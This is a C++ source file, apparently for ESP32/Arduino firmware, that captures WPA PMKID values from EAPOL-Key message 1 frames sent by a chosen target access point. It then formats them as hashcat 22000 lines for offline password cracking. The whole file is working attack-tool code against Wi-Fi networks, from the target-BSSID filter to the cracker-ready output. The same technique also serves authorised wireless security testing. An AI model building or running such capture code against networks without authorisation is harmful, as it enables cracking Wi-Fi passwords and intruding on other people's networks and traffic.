#include "pmkid.h"
#include <string.h>

static PmkidCap s_cap;
static uint8_t  s_target[6] = {0};
static bool     s_hasTarget = false;
static uint32_t s_m1seen = 0;

void pmkidReset() { memset(&s_cap, 0, sizeof(s_cap)); s_m1seen = 0; }
uint32_t pmkidM1Seen() { return s_m1seen; }

void pmkidSetTarget(const uint8_t bssid[6]) {
  s_hasTarget = false;
  if (!bssid) return;
  for (int i = 0; i < 6; i++) if (bssid[i]) { s_hasTarget = true; break; }
  if (s_hasTarget) memcpy(s_target, bssid, 6);
}

bool pmkidHave()              { return s_cap.valid; }
const PmkidCap& pmkidGet()   { return s_cap; }

// Parse an 802.11 data frame; if it is EAPOL-Key message 1 (ACK set, MIC clear)
// carrying an RSN PMKID KDE, capture the PMKID. Only one frame FROM THE AP needed.
void pmkidFeed(const uint8_t* frame, uint16_t len) {
  if (s_cap.valid) return;
  if (len < 4) return;
  uint8_t fc0 = frame[0];
  if (((fc0 >> 2) & 0x3) != 2) return;                 // data frames only
  uint8_t fc1 = frame[1];
  bool toDS = fc1 & 0x01, fromDS = fc1 & 0x02;
  uint8_t subtype = (fc0 >> 4) & 0xf;
  uint16_t hdr = (subtype & 0x08) ? 26 : 24;           // QoS data has +2
  if (toDS && fromDS) hdr += 6;                         // 4-address (WDS/mesh) frame
  if (len < hdr + 8 + 99) return;                      // header + LLC + EAPOL thru key-data-len

  const uint8_t* llc = frame + hdr;
  static const uint8_t EAPOL_LLC[8] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E};
  if (memcmp(llc, EAPOL_LLC, 8) != 0) return;

  const uint8_t* e = frame + hdr + 8;
  uint16_t eAvail = len - (hdr + 8);
  if (e[1] != 3) return;                               // EAPOL packet type = Key
  uint16_t keyInfo = ((uint16_t)e[5] << 8) | e[6];
  bool ack = keyInfo & 0x0080, mic = keyInfo & 0x0100;
  if (!ack || mic) return;                             // message 1 only

  const uint8_t* a1 = frame + 4;
  const uint8_t* a2 = frame + 10;
  const uint8_t* ap  = toDS ? a1 : a2;                 // BSSID
  const uint8_t* sta = toDS ? a2 : a1;
  if (s_hasTarget && memcmp(ap, s_target, 6) != 0) return;
  s_m1seen++;                                          // an M1 we could extract a PMKID from

  uint16_t kdLen = ((uint16_t)e[97] << 8) | e[98];     // key data length
  const uint8_t* kd = e + 99;
  if ((uint16_t)(99 + kdLen) > eAvail) kdLen = (eAvail > 99) ? (eAvail - 99) : 0;

  // Walk the key-data KDEs looking for the RSN PMKID KDE:
  //   tag 0xDD, len, OUI 00-0F-AC, data-type 0x04, PMKID[16]
  uint16_t i = 0;
  while ((uint16_t)(i + 2) <= kdLen) {
    uint8_t tag = kd[i];
    uint8_t l   = kd[i + 1];
    if (tag != 0xDD) break;                            // 0x00 padding / unknown -> stop
    if ((uint16_t)(i + 2 + l) > kdLen) break;
    const uint8_t* b = kd + i + 2;
    if (l >= 4 + 16 && b[0] == 0x00 && b[1] == 0x0F && b[2] == 0xAC && b[3] == 0x04) {
      memcpy(s_cap.pmkid, b + 4, 16);
      memcpy(s_cap.apMac, ap, 6);
      memcpy(s_cap.staMac, sta, 6);
      __sync_synchronize();     // publish fields before the valid flag (dual-core)
      s_cap.valid = true;
      return;
    }
    i += 2 + l;
  }
}

static void appendHex(String& o, const uint8_t* b, size_t n) {
  static const char* H = "0123456789abcdef";
  for (size_t i = 0; i < n; i++) { o += H[b[i] >> 4]; o += H[b[i] & 0xf]; }
}

size_t pmkidHc22000(const char* essid, uint8_t* out, size_t cap) {
  if (!s_cap.valid || cap == 0) return 0;
  String o = "WPA*01*";
  appendHex(o, s_cap.pmkid, 16);                       o += "*";
  appendHex(o, s_cap.apMac, 6);                        o += "*";
  appendHex(o, s_cap.staMac, 6);                       o += "*";
  appendHex(o, (const uint8_t*)essid, strlen(essid));  o += "***\n";
  size_t n = o.length();
  if (n > cap - 1) n = cap - 1;
  memcpy(out, o.c_str(), n);
  out[n] = 0;
  return n;
}
